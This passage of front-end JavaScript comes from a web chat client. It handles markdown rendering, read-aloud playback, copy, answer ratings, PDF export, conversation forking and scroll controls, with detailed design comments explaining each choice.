  // a directive, not content, so it never renders (code blocks skip inlineMd
  // and keep it literal). Stripping here covers streaming, replay, and reload.
  let rest = text.replace(/\[no-chips\]/gi, "");
  while (rest) {
    const inline = rest.match(INLINE_RE);
    const imageLinkMatch = rest.match(IMAGE_LINK_RE);
    const math = findMath(rest);
    // A tie goes to the image-link: starting at the same index it is the more
    // specific reading, and INLINE_RE would otherwise tear it into three nodes.
    const nested =
      imageLinkMatch && (!inline || imageLinkMatch.index <= inline.index);
    let match = nested ? imageLinkMatch : inline;
    // Maths wins only by starting FIRST: `**$h$**` is bold holding maths (the
    // strong branch recurses into inlineMd), `$\text{**a**}$` is maths.
    const maths = math && (!match || math.index < match.index);
    if (maths) match = math;
    if (!match) {
      frag.appendChild(document.createTextNode(rest));
      break;
    }
    if (match.index > 0) {
      frag.appendChild(document.createTextNode(rest.slice(0, match.index)));
    }
    if (maths) {
      const end = match.index + match.length;
      frag.appendChild(mathNode(rest.slice(match.index, end), match.tex, match.display));
      rest = rest.slice(end);
      continue;
    }
    if (nested) {
      frag.appendChild(imageLink(match[1], match[2], match[3]));
    } else if (match[1]) {
      const code = document.createElement("code");
      code.textContent = match[1].slice(1, -1);
      frag.appendChild(code);
    } else if (match[2]) {
      const strong = document.createElement("strong");
      strong.appendChild(inlineMd(match[2].slice(2, -2)));
      frag.appendChild(strong);
    } else if (match[3]) {
      const em = document.createElement("em");
      em.appendChild(inlineMd(match[3].slice(1, -1)));
      frag.appendChild(em);
    } else if (match[4]) {
      const del = document.createElement("del");
      del.appendChild(inlineMd(match[4].slice(2, -2)));
      frag.appendChild(del);
    } else if (match[7] !== undefined) {
      frag.appendChild(quickReplyChip(match[7], match[8]));
    } else if (match[10] !== undefined) {
      frag.appendChild(inlineImage(match[9], match[10]));
    } else if (match[12] !== undefined) {
      // Not a file after all (a site-relative link the model wrote by hand):
      // leave the source visible rather than render an anchor that 404s on our
      // own origin, which is what it did before.
      frag.appendChild(fileChip(match[11], match[12])
                       || document.createTextNode(match[0]));
    } else if (match[13] !== undefined) {
      frag.appendChild(controlChip(match[13]));
    } else if (match[14] !== undefined) {
      frag.appendChild(itemActionMark(match[14], match[15], match[16]));
    } else {
      const embed = embedForLink(match[5], match[6]);
      if (embed) {
        frag.appendChild(embed);
      } else {
        const link = externalAnchor(match[6]);
        link.appendChild(inlineMd(match[5]));
        frag.appendChild(link);
      }
    }
    rest = rest.slice(match.index + match[0].length);
  }
  return frag;
}

// ---- read aloud (Web Speech API) -----------------------------------------
// Native speechSynthesis: offline, no audio-generation API, and iOS allows
// it because speak() runs inside the button's tap gesture. Answers are
// spoken as a queue of paragraph-sized chunks (the API can't seek, so
// chunking is what makes prev/next skip possible — and it sidesteps
// Chrome's stall on long utterances). One player is active at a time; its
// speaker button expands into prev / pause / next / speed / stop controls.
const TTS_OK = "speechSynthesis" in window && "SpeechSynthesisUtterance" in window;

const TTS_RATES = [0.8, 1, 1.2, 1.4, 1.6, 1.8, 2];
const TTS_RATE_KEY = "aish-tts-rate"; // device-local, like the wrap toggle
let ttsRate = parseFloat(localStorage.getItem(TTS_RATE_KEY));
if (!TTS_RATES.includes(ttsRate)) ttsRate = 1;

const player = {
  box: null,      // the active answer's .tts container
  chunks: [],
  index: 0,
  lang: "en-US",
  paused: false,
  seq: 0,         // bumped on every cancel/skip so stale onend callbacks no-op
  utterance: null, // held so WebKit can't GC it mid-speech (kills onend)
};

// Listening to an answer is passive, so the phone's idle timer sleeps the
// screen mid-playback (#96). Hold a Screen Wake Lock while TTS is speaking.
let wakeLock = null;

async function acquireWakeLock() {
  if (!("wakeLock" in navigator) || wakeLock) return;
  try {
    wakeLock = await navigator.wakeLock.request("screen");
    wakeLock.addEventListener("release", () => { wakeLock = null; });
  } catch (err) {
    console.warn(`wake lock request failed: ${err.name}`);
  }
}

function releaseWakeLock() {
  const held = wakeLock;
  wakeLock = null; // clear first so a re-acquire can't race the async release
  if (held) held.release().catch(() => {});
}

// iOS drops the wake lock whenever the page is hidden (screen off, app
// switch). Re-take it on return if we're still mid-answer.
document.addEventListener("visibilitychange", () => {
  if (document.visibilityState === "visible" && player.box && !player.paused) {
    acquireWakeLock();
  }
});

function svgIcon(cls, build) {
  const NS = "http://www.w3.org/2000/svg";
  const make = (tag, attrs) => {
    const node = document.createElementNS(NS, tag);
    for (const [key, value] of Object.entries(attrs)) node.setAttribute(key, value);
    return node;
  };
  const svg = make("svg", { viewBox: "0 0 24 24", class: cls });
  build(make, svg);
  return svg;
}

function speakerIcon() {
  return svgIcon("i-speak", (make, svg) => {
    const g = make("g", { fill: "none", stroke: "currentColor", "stroke-width": "1.7",
      "stroke-linecap": "round", "stroke-linejoin": "round" });
    g.appendChild(make("path", {
      d: "M11.5 5.5 7.4 9H4.8a.8.8 0 0 0-.8.8v4.4a.8.8 0 0 0 .8.8h2.6l4.1 3.5z",
    }));
    g.appendChild(make("path", { d: "M15 9.3a4 4 0 0 1 0 5.4" }));
    g.appendChild(make("path", { d: "M17.6 6.8a7.6 7.6 0 0 1 0 10.4" }));
    svg.appendChild(g);
  });
}

function trashIcon() {
  return svgIcon("i-trash", (make, svg) => {
    const g = make("g", { fill: "none", stroke: "currentColor", "stroke-width": "1.7",
      "stroke-linecap": "round", "stroke-linejoin": "round" });
    g.appendChild(make("path", { d: "M4.5 6.5h15" }));
    g.appendChild(make("path", { d: "M9.5 6.5V5a1.5 1.5 0 0 1 1.5-1.5h2A1.5 1.5 0 0 1 14.5 5v1.5" }));
    g.appendChild(make("path", { d: "M6.5 6.5 7.4 19a1.5 1.5 0 0 0 1.5 1.4h6.2a1.5 1.5 0 0 0 1.5-1.4l.9-12.5" }));
    g.appendChild(make("path", { d: "M10.5 10v6.5M13.5 10v6.5" }));
    svg.appendChild(g);
  });
}

function pencilIcon() {
  return svgIcon("i-pencil", (make, svg) => {
    const g = make("g", { fill: "none", stroke: "currentColor", "stroke-width": "1.7",
      "stroke-linecap": "round", "stroke-linejoin": "round" });
    g.appendChild(make("path", { d: "M4.5 19.5h3.6L19.4 8.2a2 2 0 0 0-2.9-2.9L5.2 16.6z" }));
    g.appendChild(make("path", { d: "M13.8 7l3.2 3.2" }));
    svg.appendChild(g);
  });
}

function pauseIcon() {
  return svgIcon("i-pause", (make, svg) => {
    svg.appendChild(make("rect", { x: "7", y: "6", width: "3.4", height: "12", rx: "1.4", fill: "currentColor" }));
    svg.appendChild(make("rect", { x: "13.6", y: "6", width: "3.4", height: "12", rx: "1.4", fill: "currentColor" }));
  });
}

function playIcon() {
  return svgIcon("i-play", (make, svg) => {
    svg.appendChild(make("path", {
      d: "M8.6 6.3v11.4a.7.7 0 0 0 1.07.6l8.9-5.7a.7.7 0 0 0 0-1.2l-8.9-5.7a.7.7 0 0 0-1.07.6z",
      fill: "currentColor",
    }));
  });
}

function skipSvg(forward) {
  return svgIcon(forward ? "" : "", (make, svg) => {
    if (forward) {
      svg.appendChild(make("path", {
        d: "M6.5 7.4v9.2a.7.7 0 0 0 1.08.59l7.2-4.6a.7.7 0 0 0 0-1.18l-7.2-4.6A.7.7 0 0 0 6.5 7.4z",
        fill: "currentColor",
      }));
      svg.appendChild(make("rect", { x: "16.2", y: "6.6", width: "1.9", height: "10.8", rx: ".95", fill: "currentColor" }));
    } else {
      svg.appendChild(make("path", {
        d: "M17.5 7.4v9.2a.7.7 0 0 1-1.08.59l-7.2-4.6a.7.7 0 0 1 0-1.18l7.2-4.6a.7.7 0 0 1 1.08.59z",
        fill: "currentColor",
      }));
      svg.appendChild(make("rect", { x: "5.9", y: "6.6", width: "1.9", height: "10.8", rx: ".95", fill: "currentColor" }));
    }
  });
}

function xIcon() {
  return svgIcon("", (make, svg) => {
    svg.appendChild(make("path", { d: "M7.5 7.5l9 9M16.5 7.5l-9 9", fill: "none",
      stroke: "currentColor", "stroke-width": "2", "stroke-linecap": "round" }));
  });
}

// ---- copy to clipboard ---------------------------------------------------
function copyIcon() {
  return svgIcon("i-copy", (make, svg) => {
    const g = make("g", { fill: "none", stroke: "currentColor", "stroke-width": "1.7",
      "stroke-linecap": "round", "stroke-linejoin": "round" });
    g.appendChild(make("rect", { x: "8.6", y: "8.6", width: "10.6", height: "10.6", rx: "2.4" }));
    g.appendChild(make("path", { d: "M5.4 15.4h-.6a2 2 0 0 1-2-2V6a2 2 0 0 1 2-2h7.4a2 2 0 0 1 2 2v.6" }));
    svg.appendChild(g);
  });
}

function checkIcon() {
  return svgIcon("i-check", (make, svg) => {
    svg.appendChild(make("path", { d: "M5 12.8l4.4 4.4 9.4-10", fill: "none",
      stroke: "currentColor", "stroke-width": "2", "stroke-linecap": "round",
      "stroke-linejoin": "round" }));
  });
}

async function copyText(text) {
  // navigator.clipboard exists only in secure contexts; aish-web is often
  // plain http on the LAN, so fall back to the execCommand-on-a-textarea
  // trick (readonly keeps the iOS keyboard from flashing open).
  if (navigator.clipboard && window.isSecureContext) {
    try {
      await navigator.clipboard.writeText(text);
      return true;
    } catch { /* permission hiccup — try the fallback */ }
  }
  const ta = document.createElement("textarea");
  ta.value = text;
  ta.setAttribute("readonly", "");
  ta.style.position = "fixed";
  ta.style.top = "0";
  ta.style.opacity = "0";
  document.body.appendChild(ta);
  ta.focus({ preventScroll: true });
  ta.select();
  ta.setSelectionRange(0, text.length);
  let ok = false;
  try { ok = document.execCommand("copy"); } catch { ok = false; }
  ta.remove();
  return ok;
}

// [RATING]
// 👍/👎 on an answer, with an optional reason (#207). Two properties matter and
// both are deliberate:
//
//   The tap records IMMEDIATELY. A rating that waits for a comment is a rating
//   that mostly does not happen, and the count is the part the rules engine
//   needs — it is how "is he still correcting turns that passed every rule"
//   gets answered at all. The comment box opens after, and sending it writes a
//   second record for the same turn; the ledger takes the last.
//
//   Nothing here acts on the rating. It is evidence for the weekly pass and for
//   the owner — making it steer the running session would turn a feedback
//   control into a lever the model can be pointed at.
// What was typed for a turn, kept for THIS browser session only. Switching
// thumb, or withdrawing and changing your mind, must not cost you the sentence
// you already wrote — but a comment with no verdict attached is not a rating,
// so it is never written to the log until a thumb is on. Memory, not storage.
const ratingDrafts = new Map();

function ratingDraft(turn, el) {
  if (ratingDrafts.has(turn)) return ratingDrafts.get(turn);
  const said = el && el.querySelector(".rating-said");
  return said ? said.textContent : "";
}

function ratingChip(turn, kind) {
  const btn = document.createElement("button");
  btn.type = "button";
  btn.className = `rating-chip rating-${kind}`;
  const label = kind === "up" ? "good answer" : "bad answer";
  btn.title = label;
  btn.setAttribute("aria-label", label);
  btn.append(thumbIcon(kind));
  // Do not steal focus from an open reason box. Without this the tap blurs the
  // field first, blur commits and removes it, the row loses ~20px of height,
  // and the thumb the finger was aimed at has MOVED by the time the click
  // lands — so the first tap appears to do nothing but close the box. Toolbar
  // controls beside a text field conventionally decline focus for exactly this
  // reason. The commit still happens, below, in an order we choose.
  btn.onmousedown = (e) => e.preventDefault();
  btn.onclick = () => {
    // Commit anything typed BEFORE acting, so the reason belongs to the
    // verdict it was written under and the draft is up to date for a switch.
    commitOpenReason(ratingHost(btn));
    // Tapping the lit thumb withdraws it. An opinion you cannot take back is
    // one you hesitate to give, and the count this feeds is only worth having
    // if a mistap is cheap to undo. Withdrawal is a RECORD like any other —
    // `none` written after `down` — never a deletion, so the log stays
    // append-only and the ledger's last-wins already does the right thing.
    const host = ratingHost(btn);
    const draft = ratingDraft(turn, host);
    const previous = currentRating(turn); // to put back if the verdict never lands
    const next = btn.classList.contains("on") ? "none" : kind;
    if (next === "none") {
      // The words stay in memory — changing your mind back should not cost
      // you the sentence — but they are NOT written, because a comment with
      // no verdict attached is not a rating.
      act({ type: "rate", turn, rating: next },
        { label: "clearing that rating", lost: () => markRating(turn, previous) });
      markRating(turn, next);
      closeRatingComment(btn);
      showRatingComment(host, "");
    } else {
      // Selecting, or switching thumb. The reason carries over so the record
      // stays coherent — the latest one is always verdict + reason together —
      // and the box opens pre-filled so it can be edited to match.
      act({ type: "rate", turn, rating: kind, ...(draft ? { comment: draft } : {}) },
        { label: "that rating", lost: () => markRating(turn, previous) });
      markRating(turn, kind, draft);
      openRatingComment(btn, turn, kind, draft);
    }
  };
  return btn;
}

// One drawing, used both ways: thumbs-down is the same hand rotated half a
// turn about the icon's centre. Two hand-drawn paths would drift apart the
// first time either is nudged, and these two must read as exact opposites.
function thumbIcon(kind) {
  return svgIcon(`i-thumb i-thumb-${kind}`, (make, svg) => {
    const g = make("g", {
      fill: "none", stroke: "currentColor", "stroke-width": "1.7",
      "stroke-linecap": "round", "stroke-linejoin": "round",
      ...(kind === "down" ? { transform: "rotate(180 12 12)" } : {}),
    });
    // The cuff, and the hand: thumb up the left edge, four knuckles across.
    g.appendChild(make("rect", { x: "3", y: "11.2", width: "4", height: "9", rx: "1.2" }));
    g.appendChild(make("path", {
      d: "M7 20.2v-9l4.1-8a2 2 0 0 1 1.9 2.7l-1 4.1h5.2a2.1 2.1 0 0 1 2 2.6l-1.2 5.4"
         + "a2.2 2.2 0 0 1-2.1 1.7H7z",
    }));
    svg.appendChild(g);
  });
}

// The box goes on its OWN row, under the tools — not inside them. In the chip
// row it was a flex item competing with eight 40px controls, so on a phone it
// collapsed to nothing: the keyboard opened onto a field with no width, which
// reads exactly like a broken button.
// Commit an open reason box without waiting for blur, so a tap on another
// control performs its own action AND saves what was typed.
function commitOpenReason(host) {
  const note = host && host.querySelector(".rating-note");
  if (note && note.commitReason) note.commitReason();
}

function ratingHost(btn) {
  const tools = btn.parentElement;
  return (tools && tools.parentElement) || tools;
}

function closeRatingComment(btn) {
  const host = ratingHost(btn);
  const note = host && host.querySelector(".rating-note");
  if (note) note.remove();
}

function openRatingComment(btn, turn, kind, existing) {
  const host = ratingHost(btn);
  if (!host || host.querySelector(".rating-note")) return;
  const note = document.createElement("input");
  if (existing) note.value = existing;
  note.type = "text";
  note.className = "rating-note";
  note.placeholder = kind === "up" ? "what worked? (optional)" : "what was wrong? (optional)";
  // COMMITTED ON THE WAY OUT, however you leave — Return, tapping elsewhere,
  // dismissing the keyboard. Blur used to keep the text and send nothing, so a
  // comment typed and then tapped away from was silently discarded: the log
  // recorded the tap with `comment: ""` and the owner, reasonably, reported
  // that his comment had vanished. On a phone, tapping away IS how you finish
  // typing — especially now that the box scrolls itself to mid-screen, well
  // away from the keyboard's return key.
  let committed = false;
  const commit = () => {
    if (committed) return;
    committed = true;
    stopKeepingInView();
    const comment = note.value.trim();
    // Remembered either way, so withdrawing and reselecting restores it.
    if (comment) ratingDrafts.set(turn, comment);
    else ratingDrafts.delete(turn);
    if (comment) act({ type: "rate", turn, rating: kind, comment }, { label: "that reason" });
    note.remove();
    showRatingComment(ratingHost(btn), comment);
  };
  note.commitReason = commit;   // so another control can commit it deliberately
  note.onkeydown = (e) => {
    if (e.key !== "Enter") return;
    e.preventDefault();
    commit();
  };
  note.onblur = commit;
  host.appendChild(note);

  // Focusing is not enough on a phone. The keyboard opens AFTER focus, and
  // `syncKeyboardInset` then clamps the body to the visible strip — so a note
  // that was on screen when tapped ends up under the keyboard, with nothing
  // scrolling it back. That is the whole of "I tap the thumb, the keyboard
  // opens, and there is nowhere to type": the field exists, at full width,
  // just below the fold.
  //
  // So it is scrolled into view now AND again on each viewport change while it
  // holds focus, because the keyboard arrives, animates, and settles over
  // several events rather than one.
  const keepInView = () => note.scrollIntoView({ block: "center" });
  const stopKeepingInView = () => {
    if (!window.visualViewport) return;
    visualViewport.removeEventListener("resize", keepInView);
    visualViewport.removeEventListener("scroll", keepInView);
  };
  if (window.visualViewport) {
    visualViewport.addEventListener("resize", keepInView);
    visualViewport.addEventListener("scroll", keepInView);
  }
  note.focus();
  keepInView();
}

// Applied by turn id rather than by position: a rating can be written long
// after the turn it names, and on replay they all arrive at the end.
// What this device last PAINTED for a turn, remembered by the one function
// that paints it — so reverting an unreceipted verdict ([ACK-LEDGER]) does not
// have to read the answer back out of class names, which is a second authority
// on the same fact and drifts the first time the markup is nudged.
const ratingNow = new Map(); // turn -> "up" | "down" | "none"

function currentRating(turn) {
  return ratingNow.get(turn) || "none";
}

function markRating(turn, kind, comment) {
  ratingNow.set(turn, kind);
  const el = messagesEl.querySelector(`[data-turn="${CSS.escape(turn)}"]`);
  if (!el) return;
  const tools = el.querySelector(".msg-tools");
  if (!tools) return;
  tools.querySelectorAll(".rating-chip").forEach((chip) => {
    // `none` is a withdrawal: it lights nothing.
    chip.classList.toggle("on", chip.classList.contains(`rating-${kind}`));
  });
  // A replayed reason seeds the draft, so editing after a reload starts from
  // what was written rather than from an empty box.
  if (comment) ratingDrafts.set(turn, comment);
  showRatingComment(el, kind === "none" ? "" : comment);
}

// A reason is written to the log and replayed with the rating, so it must be
// READ BACK on render too — otherwise the owner reopens a chat, sees a lit
// thumb with no words, and cannot tell what he objected to. That is worse than
// no comment at all: it looks like the note was lost.
function showRatingComment(el, comment) {
  const existing = el.querySelector(".rating-said");
  if (existing) existing.remove();
  if (!comment) return;
  const said = document.createElement("button");
  said.type = "button";
  said.className = "rating-said";
  said.title = "edit your note";
  said.textContent = comment;
  // Tapping it reopens the box, pre-filled: the thumbs toggle the verdict, so
  // without this there is no way to correct a note short of withdrawing it.
  said.onclick = () => {
    const chip = el.querySelector(".rating-chip.on");
    if (!chip) return;
    const kind = chip.classList.contains("rating-up") ? "up" : "down";
    said.remove();
    openRatingComment(chip, el.dataset.turn, kind, comment);
  };
  el.appendChild(said);
}

function copyChip(getText, label) {
  const btn = document.createElement("button");
  btn.type = "button";
  btn.className = "copy-chip";
  btn.title = label;
  btn.setAttribute("aria-label", label);
  btn.append(copyIcon(), checkIcon());
  btn.onclick = async () => {
    if (!(await copyText(getText()))) {
      showToast("copy failed — select the text manually");
      return;
    }
    btn.classList.add("ok");
    setTimeout(() => btn.classList.remove("ok"), 1300);
  };
  return btn;
}

// ---- export to PDF (issue #64) -------------------------------------------
// Conversion is server-side but fully LOCAL (see export.py) — the markdown is
// posted to /export/answer and comes back as a PDF blob the browser saves.
function pdfIcon() {
  return svgIcon("i-pdf", (make, svg) => {
    const g = make("g", { fill: "none", stroke: "currentColor", "stroke-width": "1.7",
      "stroke-linecap": "round", "stroke-linejoin": "round" });
    g.appendChild(make("path", { d: "M12 4v9.5" }));
    g.appendChild(make("path", { d: "M8.4 10.2 12 13.8l3.6-3.6" }));
    g.appendChild(make("path", { d: "M5.5 16.5v1.5a1.5 1.5 0 0 0 1.5 1.5h10a1.5 1.5 0 0 0 1.5-1.5v-1.5" }));
    svg.appendChild(g);
  });
}

function saveBlob(blob, filename) {
  const url = URL.createObjectURL(blob);
  const a = document.createElement("a");
  a.href = url;
  a.download = filename;
  document.body.appendChild(a);
  a.click();
  a.remove();
  setTimeout(() => URL.revokeObjectURL(url), 4000);
}

// Pull the server-derived (ASCII-transliterated) download name out of the
// Content-Disposition header — the server names the file from the content.
function dispositionName(response, fallback) {
  const cd = response.headers.get("Content-Disposition") || "";
  const m = cd.match(/filename\*?=(?:UTF-8'')?["']?([^"';]+)/i);
  try { return (m && decodeURIComponent(m[1])) || fallback; } catch { return fallback; }
}

async function exportAnswerPdf(markdown, btn) {
  // No title is sent: the server has THIS session's model title its own answer
  // (falling back to the answer's lead sentence), and that names both the
  // document and the download. The prompt titled the request, not the document.
  const query = new URLSearchParams();
  if (currentSession) query.set("session", currentSession);
  if (token) query.set("token", token);
  if (btn) btn.disabled = true;
  showToast("Exporting to PDF…", true);
  try {
    const response = await fetch(`${BASE}export/answer?${query}`, {
      method: "POST",
      headers: { "Content-Type": "text/markdown" },
      body: markdown,
    });
    if (!response.ok) {
      const body = await response.json().catch(() => ({}));
      showToast(`export failed: ${body.error || response.status}`);
      return;
    }
    saveBlob(await response.blob(), dispositionName(response, "aish-answer.pdf"));
    showToast("Exported");
  } catch {
    showToast("export failed — is the server reachable?");
  } finally {
    if (btn) btn.disabled = false;
  }
}

// Whole-session export (final answers only). Rendering a long session takes a
// few seconds, so this fetches the blob (rather than a fire-and-forget anchor)
// to show a sticky "Exporting…" toast that resolves to done/failed — otherwise
// pressing the shortcut or the menu item gives no sign anything happened.
let sessionExporting = false;
async function exportSessionPdf() {
  if (!currentSession || sessionExporting) return;
  sessionExporting = true;
  showToast("Exporting chat to PDF…", true);
  const query = new URLSearchParams({ session: currentSession });
  if (token) query.set("token", token);
  try {
    const response = await fetch(`${BASE}export/session?${query}`);
    if (!response.ok) {
      const body = await response.json().catch(() => ({}));
      showToast(`export failed: ${body.error || response.status}`);
      return;
    }
    saveBlob(await response.blob(), dispositionName(response, "aish-chat.pdf"));
    showToast("Chat exported");
  } catch {
    showToast("export failed — is the server reachable?");
  } finally {
    sessionExporting = false;
  }
}

function exportChip(getText) {
  const btn = document.createElement("button");
  btn.type = "button";
  btn.className = "copy-chip";
  btn.title = "export answer to PDF";
  btn.setAttribute("aria-label", "export answer to PDF");
  btn.appendChild(pdfIcon());
  btn.onclick = () => exportAnswerPdf(getText(), btn);
  return btn;
}

function forkIcon() {
  return svgIcon("i-fork", (make, svg) => {
    const g = make("g", { fill: "none", stroke: "currentColor", "stroke-width": "1.7",
      "stroke-linecap": "round", "stroke-linejoin": "round" });
    g.appendChild(make("circle", { cx: "7", cy: "5.5", r: "1.8" }));
    g.appendChild(make("circle", { cx: "7", cy: "18.5", r: "1.8" }));
    g.appendChild(make("circle", { cx: "17", cy: "9.5", r: "1.8" }));
    g.appendChild(make("path", { d: "M7 7.3v9.4" }));
    g.appendChild(make("path", { d: "M7 11.5h5a3 3 0 0 0 3-3v-.3" }));
    svg.appendChild(g);
  });
}

// [FORK-ANCHOR-START]
// Fork from a specific answer: branch the conversation up to and including this
// answer into a new session (issue #47, from-here).
//
// `answerId` NAMES the answer — the id of the assistant record behind it, minted
// where it was written and carried on `done` both live and on replay. `ordinal`
// is what this used to send, and it was wrong in the ordinary case: the browser
// counts answers as it renders them, the server counts them again over the whole
// log, and those two agree only if the browser rendered ALL of them. It had not
// — the replay is capped (#228) — so a chat whose view started at its fifteenth
// answer forked from its sixth, silently, fourteen answers of context and three
// photos short of what the owner tapped (#229).
//
// The ordinal stays only as the fallback for a transcript with no ids at all: a
// pre-trace log replayed as a flat `history` blob, where nothing identifies a
// record because the records were never written to be identified.
function forkChip(ordinal, answerId) {
  const btn = document.createElement("button");
  btn.type = "button";
  btn.className = "copy-chip";
  btn.title = "fork the conversation from here into a new chat";
  btn.setAttribute("aria-label", "fork from here");
  btn.appendChild(forkIcon());
  btn.onclick = () => {
    if (clientBusy) { showToast("can't fork while working"); return; }
    const at = answerId ? { answer: answerId } : { after: ordinal };
    act({ type: "fork", ...at }, { label: "the fork" });
  };
  return btn;
}
// [FORK-ANCHOR-END]

// [ANSWER-TOP-START]
// Jump to the START of this answer. A long reply runs off the top of the screen
// while you read it, and finding where it began means scrolling back past its
// own body — hunting for a boundary that looks like all the other text. The
// control belongs ON the answer because "this answer" is what it means; it sits
// at the FAR RIGHT of the tool row, apart from the left-hand cluster, because
// it is navigation rather than something done to the answer.
//
// The target is measured against the SCROLLER, not the window: #messages is a
// sibling below #topbar, not underneath it, so an element sitting at the
// scroller's own top is already clear of the header. Subtracting the bar's
// height on top of that (which reads plausibly, and was the first version)
// overshoots by exactly the header and lands you above the answer.
const ANSWER_TOP_GAP = 8; // breathing room above the first line
function scrollToAnswerTop(el) {
  const delta = el.getBoundingClientRect().top - messagesEl.getBoundingClientRect().top;
  const top = Math.max(0, messagesEl.scrollTop + delta - ANSWER_TOP_GAP);
  // Smooth where the platform honours it; `scrollTo` falls back to a jump when
  // it does not, so the button can never be a no-op.
  messagesEl.scrollTo({ top, behavior: "smooth" });
}

// The chip is worth showing only when the answer is TALLER than the transcript
// viewport. If it fits, then whenever you can see its tool row you can already
// see its first line — so the button would scroll nowhere, which reads as
// broken rather than as "nothing to do". Height-vs-viewport is the whole test:
// scroll position never enters it, because a fitting answer whose bottom you
// are looking at necessarily has its top on screen too.
//
// Watched rather than measured once: images, fonts and the reading-size stepper
// all change an answer's height after it is built. Guarded because the
// choreography sandboxes have no ResizeObserver.
const answerFitWatcher = typeof ResizeObserver === "function"
  ? new ResizeObserver((entries) => { for (const e of entries) syncAnswerTopChip(e.target); })
  : null;

function syncAnswerTopChip(answerEl) {
  const chip = answerEl.querySelector(".answer-top");
  if (!chip) return;
  // Compared against the bare viewport height: an answer exactly as tall as the
  // viewport HAS its first line on screen when you can see its last, so there is
  // nothing to jump to. ANSWER_TOP_GAP is breathing room for the scroll target,
  // not part of "does this fit" — folding it in here would keep the chip on a
  // fitting answer just to scroll it eight pixels, which is the "feels like it
  // didn't work" this exists to remove.
  chip.hidden = answerEl.offsetHeight <= messagesEl.clientHeight;
}

function answerTopChip(el) {
  const btn = document.createElement("button");
  btn.type = "button";
  btn.className = "copy-chip answer-top";
  btn.title = "jump to the start of this answer";
  btn.setAttribute("aria-label", "jump to the start of this answer");
  btn.appendChild(svgIcon("i-top", (make, svg) => {
    const g = make("g", { fill: "none", stroke: "currentColor", "stroke-width": "1.8",
      "stroke-linecap": "round", "stroke-linejoin": "round" });
    g.appendChild(make("path", { d: "M5 4.5h14" }));       // the line it goes to
    g.appendChild(make("path", { d: "M12 20V8.6" }));
    g.appendChild(make("path", { d: "M7.6 13 12 8.6l4.4 4.4" }));
    svg.appendChild(g);
  }));
  btn.onclick = () => scrollToAnswerTop(el);
  return btn;
}
// [ANSWER-TOP-END]

// Footer row under a finished answer: copy-as-markdown chip, plus the
// read-aloud player where speech synthesis exists.
// When the live turn began, and 0 whenever no live turn is running — the live
// trace card reads it as its clock's origin, so a stale value would date a fresh
// card from a turn that already ended. Set on a live `user` event, cleared at
// every way a turn ends (done / stopped / error). A replayed turn deliberately
// sets none: its origin is reconstructed from the steps (accountStepTime).
let turnStart = 0;
let answerTiming = 0;

// Each rendered final answer gets an ordinal so its Fork button can branch the
// conversation up to and including that answer. Reset whenever the transcript
// is rebuilt (replay/history), so it stays aligned with the log's answer order.
let renderedAnswers = 0;

// The turn id a rating names (#207) is minted for the USER message (#202's
// removal id), and the answer is rendered separately — so it is carried
// forward here, exactly as `prompt` and `answerTiming` already are, and
// populated by both the live and the history-replay paths.
let currentTurnId = "";

function attachAnswerTools(el, source, prompt, answerId) {
  const ordinal = ++renderedAnswers;
  const tools = document.createElement("div");
  tools.className = "msg-tools";
  // Order (#96): TTS first, then export/fork, Retry, and Copy last — same tight
  // spacing as before, just reordered so the two most-used actions (TTS, Copy)
  // bracket the row instead of sitting next to Retry.
  if (TTS_OK) tools.appendChild(buildTtsBox(el));
  tools.appendChild(exportChip(() => source));
  tools.appendChild(forkChip(ordinal, answerId));
  // Regenerate: only the newest answer keeps it, so retire the previous one.
  // Gate on the per-answer `prompt` (populated by both the live and the
  // history-replay paths) — the global lastUserPrompt is unset during a cold
  // reload's onHistory rebuild, which used to drop the button after reconnect.
  retireRegen();
  if (prompt) {
    const regen = document.createElement("button");
    regen.type = "button";
    regen.className = "regen-chip";
    regen.title = "regenerate";
    regen.setAttribute("aria-label", "regenerate answer");
    regen.innerHTML = RERUN_SVG;
    regen.onclick = () => rerunPrompt(prompt);
    tools.appendChild(regen);
    lastRegenBtn = regen;
  }
  if (currentTurnId) {
    el.dataset.turn = currentTurnId;
    tools.appendChild(ratingChip(currentTurnId, "up"));
    tools.appendChild(ratingChip(currentTurnId, "down"));
  }
  tools.appendChild(copyChip(() => source, "copy answer"));
  // The trailing group: readouts first, then jump-to-top LAST, hard against the
  // right edge. Grouped rather than letting each element claim its own auto
  // margin — two auto margins split the slack and would park the readout
  // mid-row — and, more importantly, because the chip must sit in the SAME
  // place on every answer. A control you reach for constantly cannot shift
  // left and right depending on whether that particular answer happened to
  // record a duration. See [ANSWER-TOP].
  const end = document.createElement("span");
  end.className = "tools-end";
  if (answerTiming) {
    const timing = document.createElement("span");
    timing.className = "answer-timing";
    timing.textContent = fmtSecs(answerTiming);
    end.appendChild(timing);
    answerTiming = 0; // one readout per answer
  }
  end.appendChild(answerTopChip(el));
  tools.appendChild(end);
  el.appendChild(tools);
  // Measured only once the row is IN the answer: run before that and the height
  // read back is the answer without its own tool row — and, for a fresh element,
  // often no layout at all, so a short answer kept a chip that did nothing.
  syncAnswerTopChip(el);
  if (answerFitWatcher) answerFitWatcher.observe(el); // …and again as it grows
}

function buildTtsBox(el) {
  const box = document.createElement("div");
  box.className = "tts";
  const mkBtn = (cls, label, ...icons) => {
    const btn = document.createElement("button");
    btn.type = "button";
    btn.className = cls;
    btn.title = label;
    btn.setAttribute("aria-label", label);
    btn.append(...icons);
    return btn;
  };
  const prev = mkBtn("t-skip t-prev", "previous paragraph", skipSvg(false));
  const main = mkBtn("t-main", "read aloud", speakerIcon(), pauseIcon(), playIcon());
  const next = mkBtn("t-skip t-next", "next paragraph", skipSvg(true));
  const rate = mkBtn("t-rate", "reading speed");
  rate.textContent = rateLabel();
  const stop = mkBtn("t-stop", "stop reading", xIcon());
  prev.onclick = () => skipChunk(-1);
  next.onclick = () => skipChunk(1);
  rate.onclick = cycleRate;
  stop.onclick = stopSpeaking;
  main.onclick = () => {
    if (player.box === box) togglePause();
    else startPlayback(box, el);
  };
  box.append(prev, main, next, rate, stop);
  return box;
}

function speakableText(el) {
  // Read what's on screen, minus code blocks (hearing code character by
  // character is noise) and the player controls. Block elements become line
  // breaks — textContent alone would run "…end.Next" together and slur.
  const parts = [];
  const walk = (node) => {
    if (node.nodeType === Node.TEXT_NODE) { parts.push(node.nodeValue); return; }
    if (node.nodeType !== Node.ELEMENT_NODE) return;
    if (node.tagName === "PRE" || node.classList.contains("msg-tools")) return;
    // A rendered equation ([MATH]) is two DOM branches of the same thing — a
    // MathML mirror carrying the TeX source, and the visual HTML — and this
    // walk has no aria-hidden check, so it would read both, garbled. Speech is
